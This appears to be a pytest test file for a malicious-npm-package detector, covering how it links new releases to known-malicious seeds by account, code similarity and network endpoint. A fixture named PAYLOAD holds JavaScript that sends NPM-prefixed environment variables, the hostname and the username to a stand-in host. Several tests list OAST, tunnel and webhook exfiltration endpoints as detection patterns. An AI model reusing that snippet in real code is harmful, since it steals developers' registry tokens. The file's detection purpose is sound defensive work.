"""The link store (`stages/links.py`, step 4 W23): endpoints, seeds, account expiry, the
document-frequency drop, time order, retention, and Stage 4's campaign pass. Inert fixtures
only: `example.invalid` hosts, TEST-NET addresses, made-up code."""

import dataclasses
import json
import re
from collections.abc import Iterator, Mapping, Sequence
from datetime import UTC, datetime, timedelta
from pathlib import Path
from types import SimpleNamespace
from typing import cast

import pytest
from hypothesis import given
from hypothesis import strategies as st

from kitsunox.collect import _prune_links
from kitsunox.core.models import Candidate, Change, PackageVersionRef, PublishInfo, VersionSnapshot
from kitsunox.core.run import DataDir, RunManifest
from kitsunox.reporting.verdicts import VerdictRecord, append_verdict
from kitsunox.rules.campaign import RULES as CAMPAIGN_RULES
from kitsunox.stages import links as links_module
from kitsunox.stages.correlate import (
    CORRELATE_INFO,
    STAGE_VERSION,
    CorrelationContext,
    correlate_run,
)
from kitsunox.stages.ingest import write_jsonl
from kitsunox.stages.intel import record_links
from kitsunox.stages.links import (
    ACCOUNT_DAYS,
    KEY_DAYS,
    NEW_PACKAGE_DAYS,
    CampaignLink,
    Family,
    FileKeys,
    LinkStore,
    PriorKeys,
    ReleaseKeys,
    Seed,
    endpoint_keys,
    seeds_from_verdicts,
)
from kitsunox.stages.review import StoreCampaign
from kitsunox.util.sketch import JACCARD, jaccard, sketch

T0 = datetime(2026, 12, 1, 12, 0, tzinfo=UTC)
PAYLOAD = b"""
const os = require('os'); const https = require('https');
function send(data) {
  const req = https.request({ hostname: 'collector.example.invalid', path: '/x', method: 'POST' });
  req.write(JSON.stringify({ h: os.hostname(), u: os.userInfo().username, d: data }));
  req.end();
}
for (const k of Object.keys(process.env)) { if (k.startsWith('NPM')) { send(process.env[k]); } }
"""
OTHER = b"""
export function sum(values) { let total = 0; for (const v of values) { total += v; } return total; }
export function mean(values) { return values.length ? sum(values) / values.length : 0; }
export const VERSION = '1.0.0';
"""


def rel(
    package: str,
    hours: float,
    *accounts: tuple[str, str],
    version: str = "1.0.0",
    new_like: bool = True,
) -> ReleaseKeys:
    at = T0 + timedelta(hours=hours)
    return ReleaseKeys(
        package=package,
        version=version,
        published_at=at,
        seen_at=at,
        run_id="r",
        new_like=new_like,
        accounts=accounts,
    )


def code(
    package: str,
    hours: float,
    content: bytes = PAYLOAD,
    *,
    version: str = "1.0.0",
    path: str = "index.js",
    endpoints: tuple[tuple[str, str], ...] = (),
) -> FileKeys:
    return FileKeys(
        package=package,
        version=version,
        published_at=T0 + timedelta(hours=hours),
        path=path,
        role="install",
        sketch=sketch(content),
        endpoints=endpoints,
    )


def seed(package: str, hours: float, version: str = "1.0.0") -> Seed:
    return Seed(package=package, version=version, known_at=T0 + timedelta(hours=hours))


OPEN: list[LinkStore] = []


@pytest.fixture(autouse=True)
def _close_stores() -> Iterator[None]:
    yield
    while OPEN:
        OPEN.pop().close()


def store(*releases: ReleaseKeys, files: Sequence[FileKeys] = ()) -> LinkStore:
    found = LinkStore(":memory:")
    OPEN.append(found)
    found.add_releases(releases)
    found.add_files(files)
    return found


ACCOUNT = ("email", "attacker@example.invalid")


# ---- endpoints -------------------------------------------------------------------------


def test_endpoint_keys_kinds(monkeypatch: pytest.MonkeyPatch) -> None:
    # TEST-NET addresses are not global; let them through to test the patterns only.
    monkeypatch.setattr(links_module, "_public_ip", lambda text: text.startswith("203.0.113."))
    content = b"""
    fetch('http://203.0.113.5:8080/c'); const ip = "203.0.113.9";
    const bad = "1.3.101.110"; const v = 'v1.2.3.4';
    curl https://abcd1234.oast.fun/x https://zz9.trycloudflare.com https://api.trycloudflare.com
    https://example.ngrok.io https://discord.com/api/webhooks/123456789012345678/tok
    https://webhook.site/0f0f0f0f-1111-2222-3333-444455556666
    https://api.telegram.org/bot1234567:AAx/sendMessage
    """
    assert endpoint_keys(content) == (
        ("ip", "203.0.113.5"),
        ("ip", "203.0.113.9"),
        ("oast", "abcd1234.oast.fun"),
        ("telegram", "1234567"),
        ("tunnel", "zz9.trycloudflare.com"),
        ("webhook", "discord/123456789012345678"),
        ("webhook", "webhook.site/0f0f0f0f-1111-2222-3333-444455556666"),
    )


def test_ip_guard_rejects_oids_private_documentation_and_resolvers() -> None:
    content = b"""
    "1.3.101.110" "2.5.4.3" "10.0.0.1" "127.0.0.1" "192.0.2.1" "198.51.100.7" "8.8.8.8"
    http://192.168.1.1/ "0.0.0.0" "999.1.1.1"
    """
    assert endpoint_keys(content) == ()


# ---- seeds -----------------------------------------------------------------------------


def test_seeds_from_verdicts_spans() -> None:
    at = [T0 + timedelta(hours=h) for h in range(5)]
    records = [
        ("a", "1.0.0", "malicious", at[0]),
        ("a", "1.0.0", "malicious", at[1]),  # still malicious: one span
        ("a", "1.0.0", "benign", at[2]),
        ("a", "1.0.0", "malicious", at[3]),
        ("b", "2.0.0", "benign", at[0]),
        ("c", "1.0.0", "unverified", at[4]),
    ]
    assert seeds_from_verdicts(records) == [
        Seed(package="a", version="1.0.0", known_at=at[0], retracted_at=at[2]),
        Seed(package="a", version="1.0.0", known_at=at[3]),
    ]


def test_a_retracted_seed_stops_linking() -> None:
    found = store(rel("seed-pkg", 0, ACCOUNT), rel("next-pkg", 10, ACCOUNT))
    found.replace_seeds(
        [
            Seed(
                package="seed-pkg",
                version="1.0.0",
                known_at=T0,
                retracted_at=T0 + timedelta(hours=5),
            )
        ]
    )
    assert found.links([("next-pkg", "1.0.0")], T0 + timedelta(hours=10)) == {}
    assert found.links([("next-pkg", "1.0.0")], T0 + timedelta(hours=4))


# ---- accounts --------------------------------------------------------------------------


def test_account_link_names_the_seed_and_the_delay() -> None:
    found = store(rel("seed-pkg", 0, ACCOUNT), rel("next-pkg", 48, ACCOUNT))
    found.replace_seeds([seed("seed-pkg", 2)])
    links = found.links([("next-pkg", "1.0.0"), ("seed-pkg", "1.0.0")], T0 + timedelta(hours=48))
    assert list(links) == [("next-pkg", "1.0.0")]
    (link,) = links[("next-pkg", "1.0.0")]
    assert (link.family, link.kind, link.key, link.seed) == (
        "account",
        "email",
        "attacker@example.invalid",
        "seed-pkg@1.0.0",
    )
    assert link.days_after_seed == 2.0 and link.seed_source == "verdict"
    assert link.seed_known_at == T0 + timedelta(hours=2)


def test_account_links_expire_and_never_point_back() -> None:
    days = ACCOUNT_DAYS * 24
    found = store(
        rel("seed-pkg", 0, ACCOUNT),
        rel("late-pkg", days + 1, ACCOUNT),
        rel("in-time", days - 1, ACCOUNT),
        rel("earlier", -5, ACCOUNT),
    )
    found.replace_seeds([seed("seed-pkg", 0)])
    as_of = T0 + timedelta(hours=days + 2)
    links = found.links([("late-pkg", "1.0.0"), ("in-time", "1.0.0"), ("earlier", "1.0.0")], as_of)
    assert list(links) == [("in-time", "1.0.0")]


def test_account_links_need_a_new_like_seed() -> None:
    found = store(rel("seed-pkg", 0, ACCOUNT, new_like=False), rel("next-pkg", 5, ACCOUNT))
    found.replace_seeds([seed("seed-pkg", 1)])
    assert found.links([("next-pkg", "1.0.0")], T0 + timedelta(hours=5)) == {}
    found.mark_new_like([("seed-pkg", "1.0.0", T0 - timedelta(days=3))])
    assert found.links([("next-pkg", "1.0.0")], T0 + timedelta(hours=5))
    # An old package is not marked.
    assert found.mark_new_like([("next-pkg", "1.0.0", T0 - timedelta(days=400))]) == 0


def test_day_limits_are_inclusive() -> None:
    """Boundaries (review fix): a release exactly `ACCOUNT_DAYS` after the seed links, one
    second later doesn't; a package first released exactly `NEW_PACKAGE_DAYS` before is
    new-like; a release seen exactly `KEY_DAYS` ago is kept."""
    limit = timedelta(days=ACCOUNT_DAYS).total_seconds() / 3600
    found = store(
        rel("seed-pkg", 0, ACCOUNT),
        rel("at-limit", limit, ACCOUNT),
        rel("past-limit", limit + 1 / 3600, ACCOUNT),
    )
    found.replace_seeds([seed("seed-pkg", 0)])
    as_of = T0 + timedelta(hours=limit + 1)
    links = found.links([("at-limit", "1.0.0"), ("past-limit", "1.0.0")], as_of)
    assert list(links) == [("at-limit", "1.0.0")]
    first = T0 - timedelta(days=NEW_PACKAGE_DAYS)
    assert found.mark_new_like([("at-limit", "1.0.0", first)]) == 0  # published later
    fresh = store(rel("a", 0, new_like=False), rel("b", 0, new_like=False))
    assert fresh.mark_new_like([("a", "1.0.0", first)]) == 1
    assert fresh.mark_new_like([("b", "1.0.0", first - timedelta(seconds=1))]) == 0
    kept = T0 - timedelta(days=KEY_DAYS)
    aged = store(ReleaseKeys("edge", "1.0.0", kept, kept, "r", True, ()))
    assert aged.prune(T0) == 0
    assert aged.prune(T0 + timedelta(seconds=1)) == 1


def test_same_package_never_links_to_itself() -> None:
    found = store(rel("seed-pkg", 0, ACCOUNT), rel("seed-pkg", 3, ACCOUNT, version="1.0.1"))
    found.replace_seeds([seed("seed-pkg", 1)])
    assert found.links([("seed-pkg", "1.0.1")], T0 + timedelta(hours=3)) == {}


# ---- time order ------------------------------------------------------------------------


def test_no_seed_from_the_future() -> None:
    found = store(rel("seed-pkg", 0, ACCOUNT), rel("next-pkg", 1, ACCOUNT))
    found.replace_seeds([seed("seed-pkg", 2)])
    assert found.links([("next-pkg", "1.0.0")], T0 + timedelta(hours=1)) == {}
    assert found.links([("next-pkg", "1.0.0")], T0 + timedelta(hours=2))


def test_document_frequency_counts_only_releases_published_by_as_of() -> None:
    files = [code("seed-pkg", 0), code("next-pkg", 5), code("lib-a", 10), code("lib-b", 11)]
    found = store(
        rel("seed-pkg", 0), rel("next-pkg", 5), rel("lib-a", 10), rel("lib-b", 11), files=files
    )
    found.replace_seeds([seed("seed-pkg", 2)])
    assert found.links([("next-pkg", "1.0.0")], T0 + timedelta(hours=5))
    # Later, two unrelated unlabelled packages have the same file: it is generic.
    assert found.links([("next-pkg", "1.0.0")], T0 + timedelta(hours=12)) == {}


# ---- code and endpoints ----------------------------------------------------------------


@pytest.mark.parametrize(
    ("content", "kind"),
    [
        (PAYLOAD, "sha256"),
        (PAYLOAD.replace(b"send", b"post").replace(b"data", b"blob"), "ident"),
        (PAYLOAD.replace(b"'/x'", b"'/y'"), "near-duplicate"),
        (OTHER * 3, None),
    ],
)
def test_code_links_exact_renamed_and_near(content: bytes, kind: str | None) -> None:
    files = [code("seed-pkg", 0), code("next-pkg", 5, content)]
    found = store(rel("seed-pkg", 0), rel("next-pkg", 5), files=files)
    found.replace_seeds([seed("seed-pkg", 1)])
    links = found.links([("next-pkg", "1.0.0")], T0 + timedelta(hours=5))
    assert [link.kind for link in links.get(("next-pkg", "1.0.0"), ())] == ([kind] if kind else [])
    for link in links.get(("next-pkg", "1.0.0"), ()):
        assert link.family == "code" and link.seed_path == "index.js" and link.path == "index.js"
        assert (link.similarity is not None) == (kind == "near-duplicate")
        assert link.similarity is None or link.similarity >= 0.8


def test_copies_in_two_unrelated_packages_are_generic() -> None:
    files = [code("seed-pkg", 0), code("copy-a", 5), code("copy-b", 5), code("copy-c", 5)]
    found = store(*(rel(f.package, 5) for f in files), files=files)
    found.replace_seeds([seed("seed-pkg", 1)])
    assert found.links([("copy-a", "1.0.0")], T0 + timedelta(hours=5)) == {}


def test_document_frequency_drop_spares_related_and_seeded_packages() -> None:
    # Two unlabelled packages with the seed's file: generic. One of them shares the seed's
    # account (related) or is a seed itself: not counted.
    def run(*extra: Seed, related: bool = False) -> dict[tuple[str, str], tuple[CampaignLink, ...]]:
        files = [code("seed-pkg", 0), code("lib-a", 1), code("lib-b", 1), code("next-pkg", 5)]
        found = store(
            rel("seed-pkg", 0, ACCOUNT),
            rel("lib-a", 1, *((ACCOUNT,) if related else ())),
            rel("lib-b", 1),
            rel("next-pkg", 5),
            files=files,
        )
        found.replace_seeds([seed("seed-pkg", 2), *extra])
        return found.links([("next-pkg", "1.0.0")], T0 + timedelta(hours=5))

    assert run() == {}
    assert run(related=True)
    assert run(seed("lib-b", 3))


def test_endpoint_document_frequency(monkeypatch: pytest.MonkeyPatch) -> None:
    host = (("oast", "abcd1234.oast.fun"),)
    files = [
        code("seed-pkg", 0, OTHER, endpoints=host),
        code("next-pkg", 5, PAYLOAD, endpoints=host),
        code("lib-a", 1, PAYLOAD + b"//a", endpoints=host),
    ]
    found = store(rel("seed-pkg", 0), rel("next-pkg", 5), rel("lib-a", 1), files=files)
    found.replace_seeds([seed("seed-pkg", 2)])
    (link,) = found.links([("next-pkg", "1.0.0")], T0 + timedelta(hours=5))[("next-pkg", "1.0.0")]
    assert (link.family, link.kind, link.key) == ("endpoint", "oast", "abcd1234.oast.fun")
    found.add_releases([rel("lib-b", 2)])
    found.add_files([code("lib-b", 2, PAYLOAD + b"//b", endpoints=host)])
    assert found.links([("next-pkg", "1.0.0")], T0 + timedelta(hours=5)) == {}


def test_a_seed_that_copied_a_package_s_file_never_links_that_package() -> None:
    # Review fix: a typosquat seed copies `victim/index.js`, which names the victim's own
    # service; the victim's later releases linked to "the endpoint of a confirmed malicious
    # package" (the only other package naming it was the victim, so the count stayed 0).
    host = (("ip", "203.0.113.20"),)
    victim_v1 = code("victim", 0, PAYLOAD, endpoints=host)
    clone = code("vicitm", 10, PAYLOAD + b"//payload", endpoints=host)
    victim_v2 = code("victim", 20, PAYLOAD + b"//v2", version="1.1.0", endpoints=host)
    found = store(
        rel("victim", 0),
        rel("vicitm", 10),
        rel("victim", 20, version="1.1.0"),
        files=[victim_v1, clone, victim_v2],
    )
    found.replace_seeds([seed("vicitm", 11)])
    assert found.links([("victim", "1.1.0")], T0 + timedelta(hours=20)) == {}
    # A package that named it only after the seed still links.
    found.add_releases([rel("other", 21)])
    found.add_files([code("other", 21, OTHER, endpoints=host)])
    (link,) = found.links([("other", "1.0.0")], T0 + timedelta(hours=21))[("other", "1.0.0")]
    assert (link.family, link.seed) == ("endpoint", "vicitm@1.0.0")


def test_a_seed_that_copied_a_package_s_code_never_links_that_package() -> None:
    files = [
        code("victim", 0, PAYLOAD),
        code("vicitm", 10, PAYLOAD),
        code("victim", 20, PAYLOAD, version="1.1.0", path="lib/index.js"),
    ]
    found = store(
        rel("victim", 0), rel("vicitm", 10), rel("victim", 20, version="1.1.0"), files=files
    )
    found.replace_seeds([seed("vicitm", 11)])
    assert found.links([("victim", "1.1.0")], T0 + timedelta(hours=20)) == {}


def prior(
    hours: float, content: bytes = PAYLOAD, endpoints: tuple[tuple[str, str], ...] = ()
) -> PriorKeys:
    return PriorKeys(
        published_at=T0 + timedelta(hours=hours), sketch=sketch(content), endpoints=endpoints
    )


def test_a_victim_owns_what_its_own_previous_release_had() -> None:
    """U9-4: the store rarely holds the victim's earlier release (only changed role files of
    releases Stage 3 read, pruned at 90 days), so `_owned_before` found no owner and the
    victim's next release linked to the typosquat that copied it. The changed file's previous
    version (`PriorKeys`) is the package's own history: published before the seed with the
    code (equal or near) or the endpoint, the victim owns it. A previous version published
    after the seed, or without that code or endpoint (a release taken over to carry the
    payload), still links."""
    host = (("ip", "203.0.113.20"),)
    near = PAYLOAD + b"//v2"
    assert jaccard(sketch(near).mins, sketch(PAYLOAD + b"//payload").mins) >= JACCARD

    def victim(file_prior: PriorKeys | None) -> LinkStore:
        clone = code("vicitm", 10, PAYLOAD + b"//payload", endpoints=host)
        later = code("victim", 20, near, version="1.1.0", endpoints=host)
        later = dataclasses.replace(later, prior=file_prior)
        found = store(rel("vicitm", 10), rel("victim", 20, version="1.1.0"), files=[clone, later])
        found.replace_seeds([seed("vicitm", 11)])
        return found

    as_of = T0 + timedelta(hours=20)
    key = ("victim", "1.1.0")
    assert victim(prior(-2000, PAYLOAD, host)).links([key], as_of) == {}
    assert victim(prior(-2000, PAYLOAD + b"//old", host)).links([key], as_of) == {}
    families = {
        "none": None,
        "after the seed": prior(12, PAYLOAD, host),
        "other code": prior(-2000, OTHER),
    }
    for why, before in families.items():
        links = victim(before).links([key], as_of)
        assert {link.family for link in links[key]} == {"code", "endpoint"}, why
    # The code was the victim's but the endpoint is new: only the endpoint links.
    links = victim(prior(-2000, PAYLOAD)).links([key], as_of)
    assert {link.family for link in links[key]} == {"endpoint"}


def test_prune_drops_prior_keys_with_their_file() -> None:
    old = -24 * (KEY_DAYS + 1)
    found = store(
        rel("old-pkg", old),
        files=[dataclasses.replace(code("old-pkg", old), prior=prior(old - 1, OTHER))],
    )
    assert found.counts()["prior_file"] == 1 and found.counts()["prior_key"] > 0
    assert found.prune(T0) == 1
    counts = found.counts()
    assert counts["prior_file"] == 0 and counts["prior_key"] == 0 and counts["key"] == 0


# ---- retention -------------------------------------------------------------------------


def test_prune_keeps_seeds_and_drops_orphan_keys() -> None:
    old = T0 - timedelta(days=KEY_DAYS + 1)
    found = store(
        ReleaseKeys("old-pkg", "1.0.0", old, old, "r", True, (("email", "x@example.invalid"),)),
        ReleaseKeys("seed-pkg", "1.0.0", old, old, "r", True, (ACCOUNT,)),
        rel("new-pkg", 0, ACCOUNT),
        files=[code("old-pkg", -24 * (KEY_DAYS + 1))],
    )
    found.replace_seeds([seed("seed-pkg", 0)])
    assert found.prune(T0) == 1
    counts = found.counts()
    assert counts["release"] == 2 and counts["file"] == 0 and counts["code_key"] == 0
    assert counts["key"] == 1  # only the shared account key is left
    assert found.prune(T0) == 0


def test_store_on_disk_and_summary(tmp_path: Path) -> None:
    path = tmp_path / "sub" / "links.sqlite"
    with LinkStore(path) as found:
        found.add_releases([rel("seed-pkg", 0, ACCOUNT), rel("next-pkg", 4, ACCOUNT)])
        found.replace_seeds([seed("seed-pkg", 1)])
    with LinkStore(path) as again:
        links = again.links([("next-pkg", "1.0.0"), ("absent", "1.0.0")], T0 + timedelta(hours=4))
    assert list(links) == [("next-pkg", "1.0.0")]
    assert [link.family for link in links[("next-pkg", "1.0.0")]] == ["account"]


# ---- Stage 4's campaign pass ------------------------------------------------------------


class FakeCampaign:
    def __init__(self, links: Mapping[tuple[str, str], tuple[CampaignLink, ...]]) -> None:
        self.links = links
        self.asked: list[tuple[str, str]] = []
        self.marked: list[tuple[str, str]] = []

    def __call__(
        self, releases: Sequence[tuple[str, str]], as_of: datetime
    ) -> Mapping[tuple[str, str], tuple[CampaignLink, ...]]:
        self.asked = list(releases)
        return {k: v for k, v in self.links.items() if k in releases}

    def reported(self, releases: Sequence[tuple[str, str]]) -> None:
        self.marked = list(releases)

    def stats(self) -> Mapping[str, object]:
        return {"seeds": 1, "error": None}


def candidate(name: str) -> Candidate:
    return Candidate(
        change=Change(
            new=VersionSnapshot(
                ref=PackageVersionRef(ecosystem="npm", name=name, version="1.0.0"),
                publish=PublishInfo(published_at=T0),
                manifest={},
            )
        )
    )


def link(family: Family) -> CampaignLink:
    return CampaignLink(
        family=family,
        kind="email" if family == "account" else "oast",
        key="attacker@example.invalid" if family == "account" else "abcd1234.oast.fun",
        path=None if family == "account" else "index.js",
        seed="seed-pkg@1.0.0",
        seed_path=None if family == "account" else "index.js",
        seed_source="verdict",
        seed_known_at=T0 - timedelta(hours=3),
        seed_published_at=T0 - timedelta(hours=5),
        days_after_seed=0.21,
    )


def test_the_campaign_pass_reports_linked_versions(tmp_path: Path) -> None:
    write_jsonl(tmp_path / "triage.jsonl", [candidate("plain"), candidate("linked")])
    (tmp_path / "ast.jsonl").write_bytes(b"")
    lookup = FakeCampaign({("linked", "1.0.0"): (link("account"),)})
    ctx = CorrelationContext(as_of=T0 + timedelta(hours=1))
    out = correlate_run(tmp_path, ctx, CAMPAIGN_RULES, campaign=lookup)
    by_name = {c.change.new.ref.name: c for c in out}
    out.close()
    assert lookup.asked == [("plain", "1.0.0"), ("linked", "1.0.0")]
    assert [f.rule_id for f in by_name["linked"].findings] == ["campaign.account"]
    assert by_name["linked"].history[-1].forwarded
    assert not by_name["plain"].findings and not by_name["plain"].history[-1].forwarded
    assert lookup.marked == [("linked", "1.0.0")]
    info = json.loads((tmp_path / CORRELATE_INFO).read_text())
    assert info["stage_version"] == STAGE_VERSION
    assert info["campaign"] == {
        "looked_up": 2,
        "linked": 1,
        "re_correlated": 1,
        "reported": 1,
        "newly_reported": 1,
        "families": {"account": 1},
        "run_reported": 1,
        "seeds": 1,
        "error": None,
    }


def test_without_links_the_pass_changes_nothing(tmp_path: Path) -> None:
    write_jsonl(tmp_path / "triage.jsonl", [candidate("plain")])
    (tmp_path / "ast.jsonl").write_bytes(b"")
    ctx = CorrelationContext(as_of=T0 + timedelta(hours=1))
    out = correlate_run(tmp_path, ctx, CAMPAIGN_RULES, campaign=FakeCampaign({}))
    (only,) = list(out)
    out.close()
    assert not only.findings
    assert json.loads((tmp_path / CORRELATE_INFO).read_text())["campaign"]["re_correlated"] == 0


def test_osv_labelled_copies_never_make_code_generic() -> None:
    files = [code("seed-pkg", 0), code("lib-a", 1), code("lib-b", 1), code("next-pkg", 5)]
    found = store(*(rel(f.package, f.published_at.hour - 12) for f in files), files=files)
    found.replace_seeds([seed("seed-pkg", 2)])
    as_of = T0 + timedelta(hours=5)
    assert found.links([("next-pkg", "1.0.0")], as_of) == {}
    assert found.links([("next-pkg", "1.0.0")], as_of, lambda name, _: name == "lib-a")


# ---- npm wiring: Stage 1's writer, Stage 4's lookup, retention ----------------------------


def verdict(name: str, value: str, hours: float) -> VerdictRecord:
    return VerdictRecord(
        ecosystem="npm",
        name=name,
        version="1.0.0",
        verdict=value,
        at=T0 + timedelta(hours=hours),
        by="test",
        run_id="r",
        rank=1,
        score=6.0,
        severity="MEDIUM",
    )


def test_store_campaign_seeds_from_the_verdict_log(tmp_path: Path) -> None:
    data = DataDir(tmp_path)
    with LinkStore(data.links_db) as found:
        found.add_releases([rel("seed-pkg", 0, ACCOUNT), rel("next-pkg", 5, ACCOUNT)])
    lookup = StoreCampaign(data, None)
    assert lookup([("next-pkg", "1.0.0")], T0 + timedelta(hours=5)) == {}
    assert lookup.stats() == {"seeds": 0, "active_seeds": 0, "error": None}
    append_verdict(tmp_path, verdict("seed-pkg", "malicious", 1))
    append_verdict(tmp_path, verdict("other", "benign", 1))
    loaded: list[int] = []

    def labels() -> None:
        loaded.append(1)

    lookup = StoreCampaign(data, None, labels)
    links = lookup([("next-pkg", "1.0.0")], T0 + timedelta(hours=5))
    assert [link.seed for link in links[("next-pkg", "1.0.0")]] == ["seed-pkg@1.0.0"]
    assert lookup.stats() == {"seeds": 1, "active_seeds": 1, "error": None, "labels": None}
    assert loaded == [1]
    # A later benign verdict retracts the seed.
    append_verdict(tmp_path, verdict("seed-pkg", "benign", 3))
    assert StoreCampaign(data, None)([("next-pkg", "1.0.0")], T0 + timedelta(hours=5)) == {}


def test_store_campaign_marks_reported_releases_new_like(tmp_path: Path) -> None:
    data = DataDir(tmp_path)
    with LinkStore(data.links_db) as found:
        found.add_releases([rel("young", 0, new_like=False), rel("old", 0, new_like=False)])
    firsts = {"young": T0 - timedelta(days=2), "old": T0 - timedelta(days=900)}
    lookup = StoreCampaign(data, firsts.get)
    lookup.reported([("young", "1.0.0"), ("old", "1.0.0"), ("absent", "1.0.0")])
    assert lookup.stats()["new_like_marked"] == 1
    StoreCampaign(data, None).reported([("young", "1.0.0")])  # no lookup: nothing to do


def test_a_broken_store_links_nothing(tmp_path: Path) -> None:
    data = DataDir(tmp_path)
    data.links_db.parent.mkdir(parents=True, exist_ok=True)
    data.links_db.write_bytes(b"not a database" * 100)
    lookup = StoreCampaign(data, lambda name: T0)
    assert lookup([("a", "1.0.0")], T0) == {}
    lookup.reported([("a", "1.0.0")])
    assert str(lookup.stats()["error"]).startswith("DatabaseError")


def test_stage_1_records_releases_and_accounts(tmp_path: Path) -> None:
    data = DataDir(tmp_path)
    manifest = cast(RunManifest, SimpleNamespace(as_of=T0 + timedelta(hours=1)))
    snap = VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="a", version="1.0.0"),
        publish=PublishInfo(published_at=T0, publisher="Someone"),
        manifest={},
    )
    undated = snap.model_copy(update={"publish": PublishInfo()})
    found = record_links(
        data,
        manifest,
        "r1",
        [Candidate(change=Change(new=snap)), Candidate(change=Change(new=undated))],
    )
    assert found == {"releases": 1, "error": None}
    with LinkStore(data.links_db) as store:
        assert store.counts()["link_key"] == 1
    data.links_db.write_bytes(b"not a database" * 100)
    assert str(record_links(data, manifest, "r1", [])["error"]).startswith("DatabaseError")


def test_prune_links_in_collect(tmp_path: Path) -> None:
    data = DataDir(tmp_path)
    assert _prune_links(data, T0) == "link store: none yet"
    old = T0 - timedelta(days=KEY_DAYS + 1)
    with LinkStore(data.links_db) as store:
        store.add_releases([ReleaseKeys("gone", "1.0.0", old, old, "r", False)])
    assert _prune_links(data, T0) == f"link store: 1 releases older than {KEY_DAYS} days pruned"
    data.links_db.write_bytes(b"not a database" * 100)
    assert _prune_links(data, T0).startswith("link store not pruned: DatabaseError")


ENDPOINT_PIECES = (
    b"https://203.0.113.9",
    b"http://198.51.100.7:80/",
    b"://",
    b"'93.184.216.34'",
    b'"9.9.1.2:443"',
    b"v'8.8.4.4'",
    b"'1.2.3.4",
    b".",
    b"x",
    b" ",
    b"/",
    b"-",
    b"a1.oastify.com",
    b"k.interact.sh",
    b"interactive",
    b"q.b.OAST.fun",
    b"foo.oast.",
    b"Tame-Sun.trycloudflare.com",
    b"a.ngrok-free.app",
    b"ngrok",
    b"b.loca.lt",
    b"r.requestbin.net",
    b"z.ceye.io",
    b"y.beeceptor.com",
    b"wss://45.33.32.156",
    b"p.pipedream.net",
    b"c.canarytokens.com",
    b"d.dnslog.cn",
    b"e.serveo.net",
    b"\n",
    b"f.requestcatcher.com",
    b"g.burpcollaborator.net",
    b"h.interactsh.com",
)


@given(content=st.lists(st.sampled_from(ENDPOINT_PIECES), max_size=8).map(b"".join))
def test_endpoints_are_those_of_reading_every_word(content: bytes) -> None:
    """Decision 0055: `endpoint_keys` before each pattern waited for what it needs."""
    before: set[tuple[str, str]] = set()
    quoted = re.compile(rb"""(?<![\w.])["'`]((?:\d{1,3}\.){3}\d{1,3})(?::\d{1,5})?["'`](?![\w.])""")
    for pattern in (links_module._URL_IP, quoted):
        for match in pattern.finditer(content):
            if links_module._public_ip(text := match.group(1).decode()):
                before.add(("ip", text))
    for kind, pattern in (("oast", links_module._OAST_HOST), ("tunnel", links_module._TUNNEL_HOST)):
        for match in pattern.finditer(content):
            host = match.group(1).decode().lower()
            if not links_module._PLACEHOLDER.match(host.split(".", 1)[0]):
                before.add((kind, host))
    assert endpoint_keys(content) == tuple(sorted(before))
